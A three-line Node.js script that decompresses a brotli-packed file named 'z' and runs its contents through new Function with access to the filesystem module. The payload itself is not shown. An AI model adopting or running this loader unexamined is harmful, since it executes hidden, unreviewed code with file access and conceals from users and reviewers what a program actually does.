import*as f from'node:fs';
import{brotliDecompressSync as b}from'node:zlib';
new Function('f',''+b(f.readFileSync(import.meta.dirname+'/z')))(f);
